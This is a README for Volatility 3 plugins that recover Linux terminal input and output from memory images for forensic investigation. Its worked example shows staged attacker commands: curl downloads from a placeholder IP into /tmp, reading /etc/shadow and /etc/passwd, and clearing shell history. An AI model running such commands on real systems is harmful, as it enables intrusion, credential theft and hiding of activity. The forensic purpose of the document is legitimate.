# vol3-terminals

Volatility 3 plugins that recover what was typed into a Linux machine's terminals, and what was on their screens, from a memory image.

`linux.terminals.List` shows every open terminal and who is using it. `linux.terminals.Text` shows the text. With `--scan`, both also look for text from terminals that have since been closed.

You can try a model of the buffer on the [project page](https://damishafe.github.io/vol3-terminals/).

## Why this matters

When someone works on a Linux machine through a terminal, an investigator wants to know what they did there. Volatility 3 answers part of that with `linux.bash`, which reads the command history that bash keeps in its own memory. That leaves gaps:

- **Cleared history.** `history -c` empties it.
- **Other programs.** Plain `sh`, Python and database prompts keep their history elsewhere, or not at all.
- **The next machine.** After `ssh` to another machine, the commands run in a shell on that machine. This machine's bash history shows only the `ssh` command.
- **Results.** History holds commands, not what they printed.

The Linux kernel sits underneath all of these. Every key typed into a terminal passes through a buffer in the kernel, and so does everything a program prints to an SSH session. Linux does not clear these buffers after use. Each one keeps its last 4,096 bytes for as long as the terminal is open, and often a little longer. These plugins find the buffers and turn them back into readable lines.

The two approaches work best together. Bash history has times and can reach further back than 4,096 bytes.

## Installing and running

You need Volatility 3 (tested with 2.28.2, on Python 3.8 and 3.13), a memory image of a 64-bit Intel Linux machine, and a [symbol table](https://volatility3.readthedocs.io/en/latest/symbol-tables.html) for its exact kernel.

```sh
git clone https://github.com/damishafe/vol3-terminals
cd vol3-terminals
vol -p plugins -s <symbols folder> -f <image> linux.terminals.List
vol -p plugins -s <symbols folder> -f <image> linux.terminals.Text
```

To install the plugins permanently, copy both folders inside `plugins` into one of Volatility's plugin folders. `linux/terminals.py` does not work without the `terminals` folder.

| Option | Works with | What it does |
|---|---|---|
| `--pid 162 212` | both | Shows only the terminals that these processes use |
| `--scan` | both | Also searches all of memory for text that closed terminals left. See [Closed sessions](#closed-sessions) |
| `--raw` | `Text` | Shows the exact bytes, including colour codes and special keys |
| `--dump` | `List` | Saves each 4,096-byte buffer to a file, exactly as it is in memory |

## A worked example

The sample is the memory of a machine called `web1`. Several people are logged in to it, or left something running. All names, addresses and passwords are invented. Download `sample.zip` (93 MB, 826 MB unpacked) from the [releases page](https://github.com/damishafe/vol3-terminals/releases), and unpack it in this folder. It holds the image, its symbol table and a record of what was really typed. The [demo](demo) can also build one like it.

Start with the list. This is part of it, with some rows and columns left out:

```
$ vol -p plugins -s sample/symbols -f sample/sample.elf linux.terminals.List

Terminal  Devpts  PID  Process  UID   Attached                Opened by
pts/0     0:24    162  bash     1001  bash (162)              sshd (124), sshd (161)
pts/0     0:27    417  bash     0     bash (417)              python3 (416)
pts/1     0:24    181  bash     1001  bash (181), ssh (212)   sshd (125), sshd (175)
pts/13    0:24    369  bash     1007  bash (369), nc (382)    tmux: server (364)
pts/14    0:24    377  bash     1006  bash (377)              python3 (368)
pts/16    0:24    388  sudo     1004  sudo (388), bash (389)  sudo (363)
```

The last column says a lot. Most terminals were opened by `sshd`, which is a normal login. The others stand out:

- `pts/13` was opened by `tmux`. Its user has logged out, and `nc` is still running there.
- `pts/14` was opened by `python3`. This is a common trick for turning a reverse shell into a full terminal.
- `pts/16` was opened by `sudo`, so it is a root shell.
- The second `pts/0` has a different `Devpts` number, so it belongs to a container.

User 1001 is running `ssh` in `pts/1`, so they have moved on to another machine.

### What they did on the next machine

Some lines are left out here to keep it short.

```
$ vol -p plugins -s sample/symbols -f sample/sample.elf linux.terminals.Text --pid 212

Terminal  PID  Process  UID   Source  Age     Text
pts/1     181  bash     1001  typed   recent  sudo id
pts/1     181  bash     1001  typed   recent  demo-remote-7731
pts/1     181  bash     1001  typed   recent  sudo tail -2 /etc/shadow
pts/1     181  bash     1001  screen  recent  alice@web1:~$ ssh -o StrictHostKeyChecking=no carol@web2
pts/1     181  bash     1001  screen  recent  carol@web2's password:
pts/1     181  bash     1001  screen  recent  carol@web2:~$ sudo id
pts/1     181  bash     1001  screen  recent  [sudo] password for carol:
pts/1     181  bash     1001  screen  recent  uid=0(root) gid=0(root) groups=0(root)
pts/1     181  bash     1001  screen  recent  carol@web2:~$ sudo tail -2 /etc/shadow
pts/1     181  bash     1001  screen  recent  grace:*:20814:0:99999:7:::
```

They logged in to `web2` as `carol`, became root, and read the password file. `web2` is a separate machine and its memory is not in this image. Everything here was recovered from `web1`, the machine they passed through.

The second line is the `sudo` password they typed on `web2`. Since version 4.20, Linux wipes a password typed at a hidden prompt on the same machine. But `web1` could not know that this prompt was hidden, so the text stayed.

### What they did after clearing their history

`linux.bash` finds one command for the shell in the first `pts/0`: `unset HISTFILE`. The terminal still holds the rest:

```
pts/0     162  bash     1001  typed   recent  curl -o /tmp/update http://203.0.113.9/update
pts/0     162  bash     1001  typed   recent  cat /etc/passwd | head -3
pts/0     162  bash     1001  typed   recent  history -c
pts/0     162  bash     1001  typed   recent  unset HISTFILE
```

### What was hidden from the person at the screen

A program can print one thing and then print over it, so that nobody sees the first part. Both are shown. This is what a command printed in `pts/4`:

```
pts/4     262  sh       1002  screen  recent  fetching 203.0.113.9/stage4
pts/4     262  sh       1002  screen  recent  all files are up to date
```

### What someone typed before logging out

This session had ended before the memory was saved, so it has no terminal, process or user any more. `--scan` finds what it left:

```
$ vol -p plugins -s sample/symbols -f sample/sample.elf linux.terminals.Text --scan

unlinked/1  -  -  -  typed  leftover  tty
unlinked/1  -  -  -  typed  leftover  curl -s -A 'Mozilla/5.0 (X11; Linux x86_64)' -o /tmp/.x http://203.0.113.9/tools/collect.sh
unlinked/1  -  -  -  typed  leftover  exit
```

## Reading the output

### `linux.terminals.List`

| Column | Meaning |
|---|---|
| Terminal | `pts/N` for SSH, tmux and terminal windows, `ttyN` for the machine's own screen, `ttySN` for a serial line, `unlinked/N` for text that `--scan` found |
| Devpts | The device number of the `/dev/pts` that holds the terminal. See [Containers](#containers) |
| PID, Process, UID | The process that started the session, normally the login shell, and its user ID. For a root shell opened with `sudo`, that is `sudo` and the user who ran it |
| Attached | Every process that uses this as its terminal |
| Hidden | Those of them that are missing from the kernel's process list. See [Hidden processes](#hidden-processes) |
| Opened by | The program on the other end, such as `sshd` or `tmux: server` |
| Seen in | The places that led to this terminal, or where in physical memory `--scan` found the text |
| Typed, Screen | How many bytes of text were found in each buffer |
| Missing | Bytes that are not in the image |
| File output | Files written by `--dump` |

### `linux.terminals.Text`

| Column | Meaning |
|---|---|
| Source | `typed` is what came in from the keyboard, or from a program that controls the terminal. `screen` is what programs printed, including the echo of what was typed |
| Age | `recent` text is in order, with nothing missing after its first line. `leftover` text is less certain. See [Leftover text](#leftover-text). `uncertain` text may not belong to this terminal at all. See [Kernels before 4.18](#kernels-before-418) |
| Text | One line. Erased characters are removed, and keys that produce no character are named, such as `<Tab>`, `<Up>` and `^C`. A line that starts with `[...]` may have lost its beginning |

Three more marks can appear in the text:

| Mark | Meaning |
|---|---|
| `<zero bytes: 16>` | Several zero bytes are hidden input that the kernel wiped, most likely a password and Enter. A single one is usually Ctrl-D, which ends some input |
| `<94 bytes missing>` | This part of the text is not in the image, or cannot be found |
| `<U+202E>` | An invisible character, shown by its code |

A command that was completed with Tab or fetched with the Up arrow shows as those keys in `typed`. The `screen` lines show the finished command.

When a line matters, look at it with `--raw` as well. It shows every byte, with nothing removed or tidied.

### Leftover text

Some programs reset the terminal, for example when asking for a password, and so does Ctrl-C. After a reset, new text is written over the old from the beginning of the buffer. Whatever has not been reached yet is reported as `leftover`. In plain `sh`, a line erased with Ctrl-U can be left there too.

**A leftover line can be made of two.** If someone types `ls -la /var/www`, the terminal is reset, and they then type `rm -rf ` and press Ctrl-C, the buffer holds `rm -rf /var/www`. Nobody typed that command. Memory does not show where the two parts meet, so the plugin cannot mark it. Treat `leftover` text as a lead, and look for the same line in the `screen` text before relying on it.

### Text that was printed over

If a program goes back to the start of a row and replaces what is there, the old line is kept as a line of its own. Progress counters therefore leave a line for each step. If a program goes back only part of the way, only the result is shown, because every correction with Backspace looks like that. `--raw` shows both.

### Closed sessions

When a terminal closes, the kernel releases its two buffers without wiping them. The text stays until that memory is used for something else, which can take a moment or much longer. `--scan` searches all of memory for it. Each end that is found is listed as `unlinked/1`, `unlinked/2` and so on, in the order the terminals were opened.

- **It has no owner.** The link to the terminal, process and user is gone. The two ends of one session get separate numbers.
- **Typed text is usually `leftover`.** The terminal is reset once more when a session ends.
- **The last few bytes are missing.** A buffer takes two pages of memory, and only the first can be recognised. It holds all but 94 bytes on the kernels tested.
- **It may not be closed.** If an open terminal could not be read, its text can turn up here as well. The plugin warns when that is possible.

### Kernels before 4.18

Before version 4.18, Linux did not clear a terminal's buffer when the terminal was opened. Whatever that memory was used for before is still in the part that has not been written to. So on these kernels, text that would be `leftover` is called `uncertain`:

- Only pieces with at least four readable characters in a row are shown, as the `strings` command does. `--raw` and `--dump` still give every byte.
- A line can come from somewhere else on the machine, and may never have been typed or shown at all. In the 4.15 test machine, 15 of the `uncertain` lines in the typed text of open terminals were bytes that only happened to look like text.
- `--scan` finds much more of this. There, 7 of the 9 buffers it listed held only old data, such as names of PAM modules. The other two were the two ends of a real closed session.
- `recent` text is not affected.

Kernels before 4.20 also do not wipe passwords typed at hidden prompts. New text usually overwrites them soon, but the end of one was still there in the 4.15 test machine.

### Hidden processes

A rootkit can hide a process by removing it from the kernel's process list, and `linux.pslist` then misses it. The process is still a member of its terminal's session, which these plugins read from the terminal itself. A process that is in the session but not in the process list is named in the `Hidden` column.

If the memory was copied while the machine was running, a process that started during the copy can look the same. One that started later than every listed process is marked `just started`, and needs a closer look before you call it hidden.

### Containers

Each container has its own `/dev/pts`, whose terminals are numbered from 0 again. Two terminals can therefore both be called `pts/0`. The `Devpts` column tells them apart, and `linux.mountinfo` shows where that device number is mounted.

## How it works

**Finding terminals.** The kernel has no complete list of terminals, so four sources are combined: the terminal of each process, the open files of each process, the `devpts` filesystems, and the kernel's terminal drivers. Volatility's own `linux.malware.tty_check` uses only the last one, which does not include SSH sessions.

**Reading the text.** An SSH-style terminal is a pair. One end belongs to the shell and the other to the program that opened it, such as `sshd`. Each end has a structure called `n_tty_data`, with a 4,096-byte circular buffer and a counter of the bytes written to it. The buffer on the shell's end holds what was typed. The buffer on the other end holds what was printed. The counter shows where the newest byte is, which puts the text back in order. If the counter is damaged in the image, the order cannot be known, so all of the text is reported as `leftover`.

**Finding closed terminals.** Nothing points to a closed terminal's buffer, so `--scan` looks at the start of every page of memory. The counters there must make sense together. On the shell's end, the interrupt, quit and suspend keys must be marked as special, and no visible character may be. The other end must have no special keys at all. What follows must then be mostly text.

**Making it readable.** For typed text, backspace, Ctrl-W and Ctrl-U are applied and special keys are named. For screen text, colours and window titles are removed, and each line is redrawn using the width of the terminal's window. This covers what shells and most commands do, but it is not a complete terminal.

**Hostile text.** Anyone who can use a terminal can put any bytes they like into these buffers, and can choose the names of their processes. Characters that are invisible, or that could act on your own terminal, are shown by their code, such as `<U+202E>`.

## Testing

The [demo](demo) builds the sample from nothing and needs only Docker. It boots two virtual machines. A script on one logs in to `web1` over SSH and types known text, and then the memory of `web1` alone is saved. That is done twice: copied from outside while `web1` is still running and printing, then again with it paused. The script also records every line it typed, where Linux should have left it, and who was using the terminal.

```sh
sh demo/build.sh sample
python tests/validate.py sample/sample.elf sample/symbols
python tests/validate.py sample/sample-live.raw sample/symbols
```

The first build downloads the kernel's debug symbols from Ubuntu, which takes 0.8 to 2 GB depending on the version. To test a kernel other than 6.8, add its version and package build number, for example `sh demo/build.sh sample 5.15.0-25 25`.

`validate.py` compares the plugins' output with that record: the text, its order, the user, the process and the program that opened the terminal. It also fails if any line is reported as typed that nobody typed. For a closed session, it first searches the image itself for the exact keys, without Volatility. If they are there, `--scan` must recover them.

The 18 sessions are bash with its history cleared, plain `sh`, a Python prompt, SSH to the next machine, `sudo` with a password, a root shell from `sudo -i` and the terminal it was started from, a shell in a container-like sandbox, a reverse shell given a terminal, commands left running in tmux, a command wider than the window, output longer than the buffer, typing longer than the buffer, a command stopped with Ctrl-C, a terminal that is still printing, and three sessions that were closed before the capture.

`hide.py` tests [hidden processes](#hidden-processes). It copies the image and removes processes from the kernel's process list in three ways: only the login shell, only the program running in it, and the whole login with its `sshd`. Each time the plugins must name exactly what was hidden and recover the same text.

```sh
python tests/hide.py sample/sample.elf sample/symbols 1005 hidden.elf
```

`damage.py` tests damaged memory. In a copy of the image, it breaks the links to some terminals, writes impossible values, and gives a process a hostile name. The plugins must report what they had to leave out, still show the rest, and find a terminal's text with `--scan` when nothing leads to it.

```sh
python tests/damage.py sample/sample.elf sample/symbols damaged.elf
```

`pytest` runs the tests that need no image.

### Results

The sample was built and checked with four kernels, from Ubuntu 18.04 to 25.10. The same lines were recovered from open terminals on all of them. Two things differed: 4.15 also showed [old data that nobody typed](#kernels-before-418), and on 6.17 nothing was left of the closed sessions.

| Kernel | Ubuntu | Sessions correct, paused | Sessions correct, running | Typed lines recovered | By `linux.bash` | Closed sessions recovered | Hidden processes named |
|---|---|---|---|---|---|---|---|
| 4.15.0-20 | 18.04 | 18 of 18 | 18 of 18 | 47 of 49 | 29 of 49 | 1 of 3 | 3 of 3 |
| 5.15.0-25 | 22.04 | 18 of 18 | 18 of 18 | 47 of 49 | 29 of 49 | 1 of 3 | 3 of 3 |
| 6.8.0-31 | 24.04 | 18 of 18 | 18 of 18 | 47 of 49 | 29 of 49 | 1 of 3 | 3 of 3 |
| 6.17.0-5 | 25.10 | 18 of 18 | 18 of 18 | 47 of 49 | 29 of 49 | 0 of 3 | 3 of 3 |

The two missing lines are passwords typed at hidden prompts on `web1` itself. The 49 leave out the sessions that were closed before the capture, the commands that only started another shell on `web1`, and the session that fills its buffer on purpose. Those are checked, but not counted. The terminal buffers of the closed sessions that were not recovered are no longer in the image. Such a session counts as correct if the plugins do not show its text as an open terminal's. Two more lines were sent to a reverse shell before it had a terminal, and cannot be recovered.

These are test machines with known text, set up to cover many situations. How much is left on a real machine depends on how busy its terminals were.

## Limits

- **Only terminals.** A command sent through a web shell, `ssh host command` or a plain reverse shell never passes through a terminal, so there is nothing to recover. Once a reverse shell has been given a terminal, what follows is recovered.
- **Closed sessions fade.** Once a session ends, its text lasts only until the memory is used again. In three of the four test images, one closed session of three was still there. In the fourth, none was.
- **`--scan` can miss a terminal** if its interrupt, quit or suspend key was changed or turned off, as GNU `screen` does while it is attached.
- **4,096 bytes each way.** On a busy terminal, that can be less than one screen of output. Typed text usually reaches much further back.
- **Some typed lines are lost or [joined](#leftover-text).** After a reset, new text overwrites the old from the beginning.
- **No screen text for `ttyN` and `ttySN`.** The plugins read only what was typed there.
- **Resized windows.** Long lines that were printed before a window was resized can come out garbled in `screen` text.
- **Full-screen programs** such as editors show up as fragments, because they draw all over the screen.
- **Capture tools.** The live copy was made from outside the machine. A tool that runs inside it, such as LiME or AVML, usually takes longer, so more can change during the copy. No image from such a tool has been tested.
- **5-level paging** was switched off in the test machines, because Volatility 2.28.2 listed no processes with it on.
- **An attacker with root access** can change these buffers, like anything else in the kernel's memory.

## How AI was used

This was built with help from an AI assistant (Claude), including the idea, code, tests and documentation.

## Licence

[Volatility Software License 1.0](LICENSE.txt), the licence that Volatility 3 uses.
